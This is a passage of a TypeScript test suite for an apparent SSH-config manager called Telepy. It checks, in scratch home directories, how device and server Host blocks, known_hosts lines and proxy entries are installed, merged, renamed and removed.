import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { chmodSync, existsSync, mkdtempSync, mkdirSync, readFileSync, statSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { adaptForShell, compactMarked, CARRIER_TARGETS, carrierCommand, carrierFor, CLIENT_CONFIG_KEYWORDS, hasInclude, INCLUDE_BLOCK, installCommand, LAPTOP_CARRIER, markedBlocks, parseServerStanzas, parseStanzas, removeCommand, removeOtherNamesCommand, splitServer, stanzaText, trustedStanza, type ConfigShell, type ConfigStanza } from "./sshConfig.ts";

// 伺服器區塊叫 telepy-<網域>-<port>（= 它的 HostKeyAlias）。/ The server stanza is telepy-<domain>-<port> (= its HostKeyAlias).
const ME = "telepy-telepy.example-24242";
const LEGACY = { alias: "telepy-ssh-server", me: ME };
const server = (host: string, alias = ME): ConfigStanza => ({ alias, options: [{ key: "HostName", value: host }, { key: "HostKeyAlias", value: alias }] });
const device = (alias: string, via = ME): ConfigStanza => ({ alias, options: [{ key: "HostName", value: alias }, { key: "ProxyCommand", value: `ssh -W %h:%p ${via}` }] });
/** 舊版寫進去的：共用別名的伺服器區塊（HostKeyAlias = 那台）與跳它的裝置區塊。/ What older versions wrote. */
const legacyServer = (hostKeyAlias = ME) => `# >>> telepy telepy-ssh-server >>>\nHost telepy-ssh-server\n    HostName telepy.example\n    HostKeyAlias ${hostKeyAlias}\n# <<< telepy telepy-ssh-server <<<\n`;
const legacyDevice = (alias: string) => `# >>> telepy ${alias} >>>\nHost ${alias}\n    ProxyCommand ssh -W %h:%p telepy-ssh-server\n# <<< telepy ${alias} <<<\n`;

/** 在暫存的 HOME 跑 POSIX 指令（絕不碰真的 ~/.ssh）。/ Run a POSIX command in a scratch HOME (never the real ~/.ssh). */
function fakeHome(config: string | null) {
    const home = mkdtempSync(join(tmpdir(), "telepy-sshconfig-"));
    mkdirSync(join(home, ".ssh"));
    if (config !== null) writeFileSync(join(home, ".ssh", "config"), config);
    const read = (name: string) => {
        try {
            return readFileSync(join(home, ".ssh", name), "utf8");
        } catch {
            return "";
        }
    };
    return {
        run: (command: string) => execFileSync("/bin/sh", ["-c", command], { env: { ...process.env, HOME: home } }),
        home,
        config: () => read("config"),
        conf: () => read("telepy.conf"),
        /** ssh 實際讀到的順序：Include 那段換成 telepy.conf 的內容。/ What ssh reads: the Include replaced by telepy.conf. */
        flat: () => read("config").replace(INCLUDE_BLOCK, read("telepy.conf")),
        knownHosts: () => read("telepy_known_hosts"),
        writeKnownHosts: (text: string) => writeFileSync(join(home, ".ssh", "telepy_known_hosts"), text),
        backup: () => read("config.bak"),
        confBackup: () => read("telepy.conf.bak"),
    };
}

const hosts = (text: string) => parseStanzas(text).map((s) => s.alias);
/** 每一行 `Host …`（共用區塊的 Host 行有好幾個名稱）。/ Every `Host …` line (a shared block's holds several names). */
const hostLines = (text: string) => text.split("\n").filter((l) => /^Host /.test(l));
/**
 * 後端寫的裝置區塊的樣子：有認得出通道的 `HostKeyAlias <伺服器>-device-<id>`，其餘的行幾台都一樣（簡化版會搬進共用區塊）。
 * A device block as the backend writes it: `HostKeyAlias <server>-device-<id>` tells its tunnel, and the other lines
 * are the same for every device (the compact form moves those into a shared block).
 */
const full = (alias: string, id: number, via = ME, name = alias): ConfigStanza => ({
    alias,
    options: [
        { key: "HostName", value: name },
        { key: "Port", value: "22" },
        { key: "Compression", value: "yes" },
        { key: "User", value: "root" },
        { key: "StrictHostKeyChecking", value: "accept-new" },
        { key: "UserKnownHostsFile", value: "~/.ssh/telepy_known_hosts" },
        { key: "HostKeyAlias", value: `${via}-device-${id}` },
        { key: "ProxyCommand", value: `ssh -W %h:%p ${via}` },
    ],
});

test("parseStanzas drops comments and blank lines", () => {
    const text = "# banner\nHost a\n    HostName  a.example\n\nHost b\n    User   root\n";
    assert.deepEqual(parseStanzas(text), [
        { alias: "a", options: [{ key: "HostName", value: "a.example" }] },
        { alias: "b", options: [{ key: "User", value: "root" }] },
    ]);
});

test("installing device after device keeps one server block and every device", () => {
    const h = fakeHome("Host github.com\n    User git\n");
    h.run(installCommand("posix", [server("telepy.example"), device("pi")]));
    h.run(installCommand("posix", [server("telepy.example"), device("nas")]));
    // telepy.conf 在最上面引進來，所以 Telepy 的區塊先讀到。/ telepy.conf is included at the top, so its blocks come first.
    assert.deepEqual(hosts(h.flat()), ["pi", ME, "nas", "github.com"]);
    // 同一台再跑一次：換掉，不重複 / The same device again replaces, never duplicates
    h.run(installCommand("posix", [server("telepy.example"), device("pi")]));
    assert.deepEqual(hosts(h.flat()), ["nas", ME, "pi", "github.com"]);
    assert.equal(h.config(), INCLUDE_BLOCK + "\nHost github.com\n    User git\n");
    assert.deepEqual(hosts(h.backup()), ["github.com"]);
    assert.deepEqual(hosts(h.confBackup()), ["pi", ME, "nas"]);
});

test("a bulk install replaces what single installs wrote", () => {
    const h = fakeHome(null);
    h.run(installCommand("posix", [server("telepy.example"), device("pi")]));
    h.run(installCommand("posix", [server("telepy.example"), device("pi"), device("nas"), device("cam")]));
    assert.deepEqual(hosts(h.flat()), [ME, "pi", "nas", "cam"]);
    assert.equal(h.config(), INCLUDE_BLOCK);
});

test("an unterminated block and other people's markers are left alone", () => {
    const broken = "# >>> telepy pi >>>\nHost pi\n    HostName old\n";
    const foreign = "# >>> telepy other >>>\nHost other\n# <<< telepy other <<<\n";
    const h = fakeHome(broken + "Host keep\n    User me\n" + foreign);
    h.run(installCommand("posix", [server("telepy.example"), device("pi")]));
    assert.equal(h.config(), INCLUDE_BLOCK + "\n" + broken + "Host keep\n    User me\n" + foreign);
    assert.deepEqual(hosts(h.flat()), [ME, "pi", "pi", "keep", "other"]);
});

test("a close marker must name the block it closes", () => {
    const h = fakeHome("# >>> telepy pi >>>\nHost pi\n# <<< telepy nas <<<\nHost keep\n");
    h.run(installCommand("posix", [server("x"), device("pi"), device("nas")]));
    assert.ok(h.config().startsWith(INCLUDE_BLOCK + "\n# >>> telepy pi >>>\nHost pi\n# <<< telepy nas <<<\nHost keep\n"), h.config());
});

test("hundreds of devices in one command", () => {
    const many = Array.from({ length: 400 }, (_, i) => device(`device-${i}.lab`));
    const h = fakeHome("Host github.com\n");
    h.run(installCommand("posix", [server("telepy.example"), ...many]));
    h.run(installCommand("posix", [server("telepy.example"), ...many]));
    const got = hosts(h.flat());
    assert.equal(got.length, 402);
    assert.equal(new Set(got).size, 402);
});

test("removeCommand removes only the given aliases", () => {
    const h = fakeHome(null);
    h.run(installCommand("posix", [server("telepy.example"), device("pi"), device("nas")]));
    h.run(removeCommand("posix", ["pi"]));
    assert.deepEqual(hosts(h.flat()), [ME, "nas"]);
    // 舊版寫在 config 裡的區塊也拿得掉。/ Blocks older versions wrote into the config go too.
    const old = fakeHome(markedBlocks([server("telepy.example"), device("pi"), device("nas")]));
    old.run(removeCommand("posix", ["pi"]));
    assert.deepEqual(hosts(old.config()), [ME, "nas"]);
});

test("markedBlocks wraps every stanza", () => {
    assert.equal(markedBlocks([device("pi")]), `# >>> telepy pi >>>\nHost pi\n    HostName pi\n    ProxyCommand ssh -W %h:%p ${ME}\n# <<< telepy pi <<<\n`);
});

// ---------------------------------------------------------------- 各伺服器分開 / one block per Telepy server

const KEYS = `${ME} ssh-ed25519 AAAAnew\n`;

test("two Telepy servers keep their own server blocks and known_hosts lines", () => {
    const h = fakeHome(null);
    const other = "telepy-other.example-2222";
    h.writeKnownHosts(`${other} ssh-ed25519 AAAAother\n${ME} ssh-ed25519 AAAAold\n`);
    h.run(installCommand("posix", [server("other.example", other), device("cam", other)], `${other} ssh-ed25519 AAAAother\n`));
    h.run(installCommand("posix", [server("telepy.example"), device("pi")], KEYS));
    assert.deepEqual(hosts(h.flat()), [other, "cam", ME, "pi"]);
    // 只換掉這台的那行（舊金鑰不留），別台的留著 / Only this server's line is replaced; the other server's stays
    assert.equal(h.knownHosts(), `${other} ssh-ed25519 AAAAother\n${ME} ssh-ed25519 AAAAnew\n`);
    h.run(installCommand("posix", [server("telepy.example"), device("pi")], KEYS));
    assert.equal(h.knownHosts(), `${other} ssh-ed25519 AAAAother\n${ME} ssh-ed25519 AAAAnew\n`, "re-running adds nothing");
});

test("device host keys: a re-pinned device is replaced, one the laptop learned itself (accept-new) stays", () => {
    const h = fakeHome(null);
    const pi = `${ME}-device-3`;
    const cam = `${ME}-device-4`;
    // cam 還沒被 Telepy 釘住：筆電自己第一次連線時記下的那行。/ cam isn't pinned yet: the line the laptop learned itself.
    h.writeKnownHosts(`${pi} ssh-ed25519 AAAAoldpi\n${cam} ssh-ed25519 AAAAcam\n`);
    h.run(installCommand("posix", [server("telepy.example"), device("pi"), device("cam")], `${KEYS}${pi} ssh-ed25519 AAAAnewpi\n`));
    assert.equal(h.knownHosts(), `${cam} ssh-ed25519 AAAAcam\n${ME} ssh-ed25519 AAAAnew\n${pi} ssh-ed25519 AAAAnewpi\n`);
});

test("the old shared server block goes once nothing uses it, and only if it is this server's", () => {
    // pi 換成新的區塊，沒有人再跳 telepy-ssh-server → 舊區塊拿掉 / pi re-added, nothing jumps through it → removed
    let h = fakeHome("Host github.com\n" + legacyServer() + legacyDevice("pi"));
    h.run(installCommand("posix", [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
    assert.deepEqual(hosts(h.flat()), [ME, "pi", "github.com"]);
    assert.equal(h.config(), INCLUDE_BLOCK + "\nHost github.com\n");
    // cam 還沒重裝、還指著它 → 留著；之後 cam 也重裝 → 拿掉 / cam still uses it → kept, until cam is re-added too
    h = fakeHome(legacyServer() + legacyDevice("pi") + legacyDevice("cam"));
    h.run(installCommand("posix", [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
    assert.deepEqual(hosts(h.flat()), [ME, "pi", "telepy-ssh-server", "cam"]);
    h.run(installCommand("posix", [server("telepy.example"), device("cam")], KEYS, null, LEGACY));
    assert.deepEqual(hosts(h.flat()), ["pi", ME, "cam"]);
    // 別台 Telepy 的舊區塊（HostKeyAlias 不同）→ 不碰；它的 cam 也是別台的，同名偵測讓它留著
    // Another server's old block → untouched; its cam is that server's too, so same-name detection keeps it
    h = fakeHome(legacyServer("telepy-other.example-2222") + legacyDevice("cam"));
    h.run(installCommand("posix", [server("telepy.example"), device("cam")], KEYS, null, LEGACY));
    assert.deepEqual(hosts(h.flat()), [ME, "telepy-ssh-server", "cam"]);
    // 沒有結尾標記 → 不碰 / Unterminated → untouched
    const open = "# >>> telepy telepy-ssh-server >>>\nHost telepy-ssh-server\n    HostKeyAlias " + ME + "\n";
    h = fakeHome(open);
    h.run(installCommand("posix", [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
    assert.ok(h.config().startsWith(INCLUDE_BLOCK + "\n" + open), h.config());
});

// PowerShell：有 PWSH（pwsh 的路徑，Windows 上是內建的 powershell.exe）時才跑；路徑的 \ 換成 /（.NET 在非 Windows 不認 \）。
// PowerShell: runs only with PWSH set to a pwsh binary (on Windows, its own powershell.exe); path backslashes become /
// (.NET off Windows ignores \).
const PWSH = process.env.PWSH;

/** 在暫存的家目錄裡跑一段 PowerShell。/ Runs PowerShell in the scratch home. */
function powershellIn(home: string, command: string) {
    const script = command.replace(/\$HOME\\\.ssh\\/g, "$HOME/.ssh/").replace(/\$HOME\\\.ssh"/g, '$HOME/.ssh"').replace(/\$env:LOCALAPPDATA\\/g, "$env:LOCALAPPDATA/").replace(/\$dir\\/g, "$dir/");
    const file = join(home, "run.ps1");
    writeFileSync(file, script);
    // Windows 上 `$HOME` 不看環境變數 HOME：內建的 5.1 看 HOMEDRIVE + HOMEPATH，7 看 USERPROFILE。三個都指到暫存的那個，
    // 不然會改到跑測試的人自己的 ~/.ssh。/ On Windows `$HOME` does not come from HOME: the built-in 5.1 takes HOMEDRIVE +
    // HOMEPATH, 7 takes USERPROFILE. All of them point at the scratch one, or the person's own ~/.ssh would be edited.
    const windows = process.platform === "win32" ? { USERPROFILE: home, HOMEDRIVE: home.slice(0, 2), HOMEPATH: home.slice(2) } : {};
    const args = ["-NoProfile", "-NonInteractive", ...(process.platform === "win32" ? ["-ExecutionPolicy", "Bypass"] : []), "-File", file];
    const r = spawnSync(PWSH!, args, { env: { ...process.env, HOME: home, LOCALAPPDATA: join(home, "AppData", "Local"), ...windows }, encoding: "utf8" });
    assert.equal(r.status, 0, r.stderr + r.stdout);
    // 長的警告照視窗寬度折行：接回一行。/ A long warning wraps at the window's width: back to one line.
    return (r.stderr + r.stdout).replace(/\s+/g, " ");
}
function runShell(shell: ConfigShell, h: ReturnType<typeof fakeHome>, command: string) {
    if (shell === "posix") return h.run(command);
    powershellIn(h.home, command);
}

for (const shell of ["posix", "powershell"] as ConfigShell[]) {
    test(`${shell}: install, known_hosts merge and the old block, end to end`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        const other = "telepy-other.example-2222";
        const h = fakeHome("Host github.com\n    User git\n" + legacyServer() + legacyDevice("pi") + legacyDevice("cam"));
        h.writeKnownHosts(`${other} ssh-ed25519 AAAAother\n${ME} ssh-ed25519 AAAAold\n`);
        runShell(shell, h, installCommand(shell, [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
        assert.deepEqual(hosts(h.flat()), [ME, "pi", "github.com", "telepy-ssh-server", "cam"], "cam still uses the old block");
        assert.deepEqual(h.knownHosts().trim().split("\n"), [`${other} ssh-ed25519 AAAAother`, `${ME} ssh-ed25519 AAAAnew`]);
        runShell(shell, h, installCommand(shell, [server("telepy.example"), device("pi"), device("cam")], KEYS, null, LEGACY));
        assert.deepEqual(hosts(h.flat()), [ME, "pi", "cam", "github.com"], "no one uses the old block any more");
        assert.equal(h.config(), INCLUDE_BLOCK + "\nHost github.com\n    User git\n");
        runShell(shell, h, removeCommand(shell, ["cam"]));
        assert.deepEqual(hosts(h.flat()), [ME, "pi", "github.com"]);
    });
}

// ---------------------------------------------------------------- 同名偵測 / same-name detection

/** 跑一次、回 stderr（失敗就讓測試失敗）。/ Run once and return stderr (a failure fails the test). */
function runWithStderr(shell: ConfigShell, h: ReturnType<typeof fakeHome>, command: string): string {
    if (shell === "posix") {
        const r = spawnSync("/bin/sh", ["-c", command], { env: { ...process.env, HOME: h.home }, encoding: "utf8" });
        assert.equal(r.status, 0, r.stderr);
        return r.stderr;
    }
    return powershellIn(h.home, command);
}

for (const shell of ["posix", "powershell"] as ConfigShell[]) {
    test(`${shell}: a device another Telepy server already named is kept, and the command says so`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        const other = "telepy-other.example-2222";
        const start = markedBlocks([server("other.example", other), device("pi", other), device("cam")]) + "Host nas\n    User me\n";
        const h = fakeHome(start);
        const out = runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), device("pi"), device("cam"), device("nas")], KEYS, null, LEGACY));
        const text = h.flat();
        // pi 還是別台的；cam 換成新的（從 config 搬到 telepy.conf）；nas 加上了，而且 Telepy 的先讀到 / pi stays the other server's
        assert.deepEqual(hosts(text), [ME, "cam", "nas", other, "pi", "nas"]);
        assert.ok(text.includes(`ProxyCommand ssh -W %h:%p ${other}`), text);
        assert.equal(text.match(/^Host pi$/gm)?.length, 1);
        assert.match(out, /did not overwrite pi/);
        assert.match(out, /own Host nas outside the Telepy blocks/);
        // 再跑一次：一樣保留，不會越加越多 / Running again keeps it the same
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), device("pi"), device("cam"), device("nas")], KEYS, null, LEGACY));
        assert.deepEqual(hosts(h.flat()), [ME, "cam", "nas", other, "pi", "nas"]);
    });

    test(`${shell}: removing names leaves a block of that name that is another Telepy server's`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        // 別台伺服器有 pi；這台裝了 cam 與 nas（pi 因為撞名沒寫）。之後設了前綴，要把舊名稱 pi、cam、nas 拿掉。
        // The other server has pi; this one installed cam and nas (pi was not written, the name being taken). A prefix
        // is then set, and the earlier names pi, cam, nas are to be removed.
        const other = "telepy-other.example-2222";
        const theirs = markedBlocks([server("other.example", other), device("pi", other)]);
        const h = fakeHome(theirs + "Host keep\n    User me\n");
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), device("pi"), device("cam"), device("nas")], KEYS, null, LEGACY));
        assert.deepEqual(hosts(h.flat()), [ME, "cam", "nas", other, "pi", "keep"]);
        const out = runWithStderr(shell, h, removeCommand(shell, ["pi", "cam", "nas"], ME, LEGACY));
        const text = h.flat();
        assert.deepEqual(hosts(text), [ME, other, "pi", "keep"], text);
        assert.ok(text.includes(`ProxyCommand ssh -W %h:%p ${other}`), "the other server's pi still goes through it");
        assert.match(out, /left alone, another Telepy server uses these names here: ?pi/);
        assert.doesNotMatch(out, /outside the Telepy blocks/);
        // 沒有撞名的時候什麼都不說；檔案不存在也不出錯。/ Nothing is said without a clash; a missing file is no error.
        const quiet = fakeHome(null);
        runWithStderr(shell, quiet, installCommand(shell, [server("telepy.example"), device("cam")], KEYS, null, LEGACY));
        assert.equal(runWithStderr(shell, quiet, removeCommand(shell, ["cam", "never-there"], ME, LEGACY)).trim(), "");
        assert.deepEqual(hosts(quiet.flat()), [ME]);
        const empty = fakeHome(null);
        assert.equal(runWithStderr(shell, empty, removeCommand(shell, ["cam"], ME, LEGACY)).trim(), "");
        assert.equal(empty.config() + empty.conf(), "");
        // 舊版共用別名底下的區塊：共用區塊是這台的就拿掉，是別台的就留著。/ Blocks under the old shared alias: removed
        // when the shared block is this server's, kept when it is another's.
        const ours = fakeHome(legacyServer() + legacyDevice("pi"));
        assert.equal(runWithStderr(shell, ours, removeCommand(shell, ["pi"], ME, LEGACY)).trim(), "");
        assert.deepEqual(hosts(ours.flat()), ["telepy-ssh-server"]);
        const foreign = fakeHome(legacyServer(other) + legacyDevice("pi"));
        assert.match(runWithStderr(shell, foreign, removeCommand(shell, ["pi"], ME, LEGACY)), /left alone[^\n]*pi/);
        assert.deepEqual(hosts(foreign.flat()), ["telepy-ssh-server", "pi"]);
        // 簡化版的共用區塊（真的有共用區塊）：這台的 Host 行拿掉這些名字。/ The compact form's shared block (a real one): these names leave its Host line.
        const compact = fakeHome(null);
        runWithStderr(shell, compact, installCommand(shell, [server("telepy.example"), full("cam", 2), full("nas", 3), full("box", 4)], KEYS, null, LEGACY, { compact: true, server: ME }));
        assert.match(compact.flat(), /^# >>> telepy shared /m, "the fixture really has a shared block");
        runWithStderr(shell, compact, removeCommand(shell, ["cam", "nas"], ME, LEGACY));
        assert.deepEqual(hostLines(compact.flat()), [`Host ${ME}`, "Host box", "Host box"], compact.flat());
    });

    test(`${shell}: these devices keep only the names of now, found by what a block is and not by its name`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        const other = "telepy-other.example-2222";
        const keys = (...ids: number[]) => ids.map((id) => `${ME}-device-${id}`);
        const others = (keep: string[], ids: number[]) => removeOtherNamesCommand(shell, keep, keys(...ids), ME);
        // 別台伺服器有 pi（撞名，所以這台的 pi 當初沒寫）；這台寫了 cam、nas。之後設了前綴 work-。
        // The other server has pi (a clash, so this server's pi was never written); this one wrote cam and nas. Then
        // the prefix work- was set.
        const theirs = markedBlocks([server("other.example", other), full("pi", 9, other)]);
        let h = fakeHome(theirs + "Host keep\n    User me\n");
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full("pi", 1), full("cam", 2), full("nas", 3)], KEYS, null, LEGACY));
        assert.deepEqual(hosts(h.flat()), [ME, "cam", "nas", other, "pi", "keep"]);
        let out = runWithStderr(shell, h, others(["work-pi", "work-cam", "work-nas"], [1, 2, 3]));
        assert.match(out, /removed these devices' blocks under other names: ?cam,? nas/);
        assert.deepEqual(hosts(h.flat()), [ME, other, "pi", "keep"], "the other server's pi, the server block and a hand-written host stay");
        // 新名稱裝上去之後再跑：沒有別的名稱了，什麼都不動。/ With the new names installed, a second run finds nothing and changes nothing.
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full("work-pi", 1, ME, "pi"), full("work-cam", 2, ME, "cam"), full("work-nas", 3, ME, "nas")], KEYS, null, LEGACY));
        const settled = h.flat();
        out = runWithStderr(shell, h, others(["work-pi", "work-cam", "work-nas"], [1, 2, 3]));
        assert.match(out, /no block under another name here; nothing was changed/);
        assert.equal(h.flat(), settled);

        // 反過來：先裝新名稱、再清：只有舊的走。/ The other order: the new names first, then the cleanup: only the old go.
        h = fakeHome(null);
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full("cam", 2), full("nas", 3)], KEYS, null, LEGACY));
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full("work-cam", 2, ME, "cam"), full("work-nas", 3, ME, "nas")], KEYS, null, LEGACY));
        out = runWithStderr(shell, h, others(["work-cam", "work-nas"], [2, 3]));
        assert.match(out, /under other names: ?cam,? nas/);
        assert.deepEqual(hosts(h.flat()).sort(), [ME, "work-cam", "work-nas"].sort());

        // 名稱猜不到的三種：撞名加的 -2（裝置跟伺服器區塊同名）、帳號換了組合、通道改過名。伺服器區塊不會被當成舊名稱。
        // Three kinds a guess gets wrong: the -2 of a clash (a device named like the server block), another set of
        // accounts, a renamed tunnel. The server block is never taken for an old name.
        h = fakeHome(null);
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full(`${ME}-2`, 7, ME, ME), full("nas", 5), full("old-name", 6)], KEYS, null, LEGACY));
        out = runWithStderr(shell, h, others([`work-${ME}`, "work-nas-root", "work-nas-backup", "work-new-name"], [7, 5, 6]));
        assert.deepEqual(hosts(h.flat()), [ME], h.flat());
        for (const name of [`${ME}-2`, "nas", "old-name"]) assert.ok(out.includes(name), `${name}: ${out}`);

        // 只管這段指令裡的裝置：別的通道（8）的區塊、沒有 HostKeyAlias 的很舊的區塊都不動。
        // Only the devices of this command: another tunnel's (8) block and a very old block without HostKeyAlias stay.
        h = fakeHome(markedBlocks([device("ancient")]));
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full("cam", 2), full("elsewhere", 8)], KEYS, null, LEGACY));
        out = runWithStderr(shell, h, others(["work-cam"], [2]));
        assert.match(out, /under other names: ?cam/);
        assert.deepEqual(hosts(h.flat()).sort(), [ME, "elsewhere", "ancient"].sort());

        // 簡化版：舊名稱也從共用區塊的 Host 行離開（不然那個字還是會被帶去走 Telepy）。
        // The compact form: an old name leaves the shared block's Host line too (else the word would still be sent through Telepy).
        h = fakeHome(null);
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full("cam", 2), full("nas", 3), full("box", 4)], KEYS, null, LEGACY, { compact: true, server: ME }));
        assert.match(h.flat(), /^# >>> telepy shared /m);
        out = runWithStderr(shell, h, others(["work-cam", "work-nas", "box"], [2, 3, 4]));
        assert.match(out, /under other names: ?cam,? nas/);
        assert.deepEqual(hostLines(h.flat()), [`Host ${ME}`, "Host box", "Host box"], h.flat());

        // 同一個名稱、不同的身分：config 裡是這台裝置的舊區塊，telepy.conf 裡是別台伺服器的同名區塊，另外還有一個
        // 沒有 HostKeyAlias 的同名區塊。只有這台裝置的那一個走。
        // One name, different identities: config holds this device's old block, telepy.conf another server's block of
        // the same name, and there is one more of that name without HostKeyAlias. Only this device's goes.
        h = fakeHome(markedBlocks([server("telepy.example"), full("pi", 1)]));
        writeFileSync(join(h.home, ".ssh", "telepy.conf"), markedBlocks([server("other.example", other), full("pi", 9, other), device("pi")]));
        out = runWithStderr(shell, h, others(["work-pi"], [1]));
        assert.match(out, /under other names: ?pi/);
        assert.deepEqual(hosts(h.config()), [ME], "this device's old pi left the config");
        assert.deepEqual(hosts(h.conf()), [other, "pi", "pi"], "the other server's pi and the unrecognised one stay");
        assert.ok(h.conf().includes(`HostKeyAlias ${other}-device-9`), h.conf());

        // 前綴只換了大小寫（work- → Work-）：新名稱裝好之後清舊的，新名稱在共用區塊的 Host 行要留著。
        // The prefix changed by case alone (work- → Work-): with the new names installed, cleaning the old ones leaves
        // the new names on the shared block's Host line.
        h = fakeHome(null);
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full("work-cam", 2, ME, "cam"), full("work-nas", 3, ME, "nas")], KEYS, null, LEGACY, { compact: true, server: ME }));
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), full("Work-cam", 2, ME, "cam"), full("Work-nas", 3, ME, "nas")], KEYS, null, LEGACY, { compact: true, server: ME }));
        out = runWithStderr(shell, h, others(["Work-cam", "Work-nas"], [2, 3]));
        assert.match(out, /under other names: ?work-cam,? work-nas/);
        const kept = hostLines(h.flat());
        assert.ok(kept.includes("Host Work-cam") && kept.includes("Host Work-nas") && kept.some((l) => /^Host (Work-cam Work-nas|Work-nas Work-cam)$/.test(l)) && !kept.some((l) => /work-/.test(l)), JSON.stringify(kept));

        // 裝置 1 改名了（pi → cam），舊區塊還在 config；pi 這個名稱後來被這台伺服器的裝置 5 接手，寫在簡化版的
        // telepy.conf 裡。從 cam 的安裝畫面清理：裝置 1 的舊區塊走，裝置 5 的 pi 連同它在共用行上的名稱都留著。
        // Device 1 was renamed (pi → cam) and its old block is still in config; the name pi was then taken by device 5 of
        // this server, written in a compact telepy.conf. Cleaning from cam's installer: device 1's old block goes,
        // device 5's pi stays, its name on the shared line too.
        h = fakeHome(markedBlocks([full("pi", 1)]));
        writeFileSync(join(h.home, ".ssh", "telepy.conf"), compactMarked(markedBlocks([server("telepy.example"), full("pi", 5), full("nas", 3), full("box", 4)])));
        assert.match(h.conf(), /^# >>> telepy shared /m, "the fixture really has a shared block");
        const sharedBefore = hostLines(h.conf()).find((l) => l.split(" ").length > 2);
        out = runWithStderr(shell, h, others(["cam"], [1]));
        assert.match(out, /under other names: ?pi/);
        assert.equal(h.config().trim(), "", "device 1's old block left the config");
        assert.ok(h.conf().includes(`HostKeyAlias ${ME}-device-5`), "device 5's pi stays");
        assert.equal(hostLines(h.conf()).find((l) => l.split(" ").length > 2), sharedBefore, "and keeps its place on the shared line");
        // 留下來的同名區塊是別台伺服器的：這台共用行上的那個名稱就沒有主人了，要放掉。
        // When the block of that name that stays is another server's, the name on this server's shared line has no
        // owner left and goes.
        h = fakeHome(null);
        writeFileSync(join(h.home, ".ssh", "telepy.conf"), compactMarked(markedBlocks([server("telepy.example"), full("pi", 1), full("nas", 3), full("box", 4)])) + markedBlocks([server("other.example", other)]));
        writeFileSync(join(h.home, ".ssh", "config"), markedBlocks([full("pi", 9, other)]));
        out = runWithStderr(shell, h, others(["cam"], [1]));
        assert.match(out, /under other names: ?pi/);
        assert.ok(!hostLines(h.conf()).some((l) => l.split(" ").length > 2 && l.split(" ").includes("pi")), h.conf());
        assert.ok(h.config().includes(`HostKeyAlias ${other}-device-9`), "the other server's pi stays");

        // 檔案都不存在：說沒有，不出錯、不產生檔案。/ No file at all: it says none, without an error or a new file.
        h = fakeHome(null);
        assert.match(runWithStderr(shell, h, others(["work-cam"], [2])), /nothing was changed/);
        assert.equal(h.config() + h.conf() + h.backup() + h.confBackup(), "");
    });

    test(`${shell}: a host of your own that still goes through a removed name is named, and left as it was`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        const other = "telepy-other.example-2222";
        const keys = (...ids: number[]) => ids.map((id) => `${ME}-device-${id}`);
        /** 指令說的那一句裡的每一項（PowerShell 會把長的警告折行）。/ Every item of the sentence (PowerShell wraps a long warning). */
        const left = (out: string) => {
            const said = /a name that exists\): ?(.*)$/.exec(out.replace(/\x1b\[[0-9;]*m/g, "").replace(/\s+/g, " ").trim());
            return said ? said[1].split(", ").map((x) => x.trim()).sort() : [];
        };
        /** 手寫的一段（網路頁貼的區網主機就是這個樣子）。/ A hand-written section (what the Network page's LAN block looks like). */
        const own = (name: string, ...lines: string[]) => `Host ${name}\n    HostName 192.168.1.9\n${lines.map((l) => `    ${l}\n`).join("")}`;
        // 每一種寫法：算不算「還經過 nas」。/ Every way to write it, and whether it still goes through nas.
        const forms: [string, string[], boolean][] = [
            ["plain", ["User me", "ProxyJump nas"], true],
            ["account-and-port", ["ProxyJump me@nas:2222"], true],
            ["equals", ["ProxyJump=nas"], true],
            ["lowercase-key", ["proxyjump nas"], true],
            ["second-hop", ["ProxyJump bastion,nas"], true],
            ["url", ["ProxyJump ssh://me@nas:22"], true],
            ["brackets", ["ProxyJump [nas]:22"], true],
            ["then-a-comment", ["ProxyJump nas # the box in the cupboard"], true],
            ["command", ["ProxyCommand ssh -W %h:%p nas"], true],
            ["command-account", ["ProxyCommand ssh -W %h:%p me@nas"], true],
            ["command-quoted", ["ProxyCommand ssh -W \"%h:%p\" nas"], true],
            ["single-quotes", ["ProxyJump 'nas'"], true],
            // ProxyCommand 只認一字不差的 `ssh -W %h:%p <目的地>`；其餘的是 shell 指令，不讀也不猜，所以帳號、選項的
            // 值、別的程式的參數都不會被當成裝置。/ Of ProxyCommand only the exact `ssh -W %h:%p <destination>` is
            // read; anything else is a shell command, neither read nor guessed, so an account, an option's value or
            // another program's argument is never taken for a device.
            ["command-by-path", ["ProxyCommand /usr/bin/ssh -q -W %h:%p nas"], false],
            ["command-options", ["ProxyCommand ssh -o \"StrictHostKeyChecking no\" -W %h:%p nas"], false],
            ["command-joined-options", ["ProxyCommand ssh -qW %h:%p nas"], false],
            ["an-account", ["ProxyCommand ssh -l nas -W %h:%p bastion"], false],
            ["a-joined-account", ["ProxyCommand ssh -ql nas -W %h:%p bastion"], false],
            ["a-quoted-account", ["ProxyCommand ssh -l \"my nas\" -W %h:%p bastion"], false],
            ["a-carrier-option", ["ProxyCommand /usr/local/bin/telepy _carrier --url wss://t.example/ws --prefer nas --server x"], false],
            ["another-program", ["ProxyCommand nc nas 22"], false],
            ["fixed-with-a-comment", ["ProxyJump work-nas # formerly nas"], false],
            ["no-jump", ["ProxyJump none"], false],
